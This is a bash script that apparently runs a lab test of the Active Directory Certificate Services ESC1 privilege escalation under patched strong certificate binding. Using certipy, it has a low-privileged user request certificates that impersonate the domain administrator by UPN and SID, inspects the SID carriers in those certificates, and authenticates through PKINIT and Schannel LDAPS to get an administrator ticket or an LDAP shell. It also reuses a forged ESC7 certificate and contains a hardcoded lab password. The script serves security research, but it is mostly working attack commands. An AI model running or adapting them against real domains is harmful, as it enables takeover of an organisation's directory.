#!/bin/bash
# 05-707.sh - ESC1 items on the patched pair: request shapes, carrier separation,
# Schannel. Runs on Kali in /tmp/pfin at SCBE=2 (caller sets the state).
set -u
export PATH=$HOME/.local/bin:$HOME/cep/bin:$PATH; unset KRB5CCNAME
D=10.0.0.10; T=10.0.0.11
A=(-u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $D -ns $D)
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }
cinspect() {
  local n="$1"
  certipy cert -pfx "$n.pfx" -nokey -out "$n.pem" >/dev/null 2>&1
  openssl x509 -in "$n.pem" -outform DER 2>/dev/null > "$n.der"
  openssl x509 -in "$n.pem" -text -noout > "$n-cert.txt" 2>&1
  if xxd -p "$n.der" | tr -d '\n' | grep -q 06092b0601040182371902; then echo "$n SID_EXT=PRESENT"; else echo "$n SID_EXT=ABSENT"; fi
  if strings "$n.der" | grep -q 'tag:microsoft.com,2022-09-14:sid:'; then echo "$n SAN_URL=PRESENT"; else echo "$n SAN_URL=ABSENT"; fi
}

say "0 request ESC1-SAN, SAN UPN administrator, no -sid"
certipy req "${A[@]}" -target $T -ca LAB-CA01-CA -template ESC1-SAN \
  -upn administrator@lab.local -out san-only 2>&1 | tee san-only-req.txt

say "1 request ESC1-SAN, SAN UPN administrator, -sid -500"
certipy req "${A[@]}" -target $T -ca LAB-CA01-CA -template ESC1-SAN \
  -upn administrator@lab.local -sid 'S-1-5-21-1111111111-2222222222-3333333333-500' -out san-sid 2>&1 | tee san-sid-req.txt

say "2 carrier and shape"
cinspect san-only | tee carriers.txt
cinspect san-sid | tee -a carriers.txt

say "3 PKINIT at SCBE=2: san-only (expect rejection)"
KRB5CCNAME=/tmp/pfin/saon.ccache timeout 180 certipy auth -pfx san-only.pfx -dc-ip $D -ns $D 2>&1 | tee auth-san-only.txt

say "4 PKINIT at SCBE=2: san-sid (expect TGT as administrator)"
KRB5CCNAME=/tmp/pfin/sasid.ccache timeout 180 certipy auth -pfx san-sid.pfx -dc-ip $D -ns $D 2>&1 | tee auth-san-sid.txt

say "5 extension-only carrier: reused ESC7 forged leaf (SID ext, no SAN)"
if [ -f leaf-sid.pfx ]; then
  KRB5CCNAME=/tmp/pfin/extonly.ccache timeout 180 certipy auth -pfx leaf-sid.pfx -dc-ip $D -ns $D 2>&1 | tee auth-ext-only.txt
else
  echo 'leaf-sid.pfx missing' | tee auth-ext-only.txt
fi

say "6 Schannel: san-only over LDAPS (whoami through -ldap-shell)"
printf 'whoami\nexit\n' | timeout 120 certipy auth -pfx san-only.pfx -dc-ip $D -ns $D -ldap-shell 2>&1 | tee schannel-san-only.txt

say "7 Schannel: san-sid over LDAPS"
printf 'whoami\nexit\n' | timeout 120 certipy auth -pfx san-sid.pfx -dc-ip $D -ns $D -ldap-shell 2>&1 | tee schannel-san-sid.txt

echo "RESULT: ROW5_707_DONE"
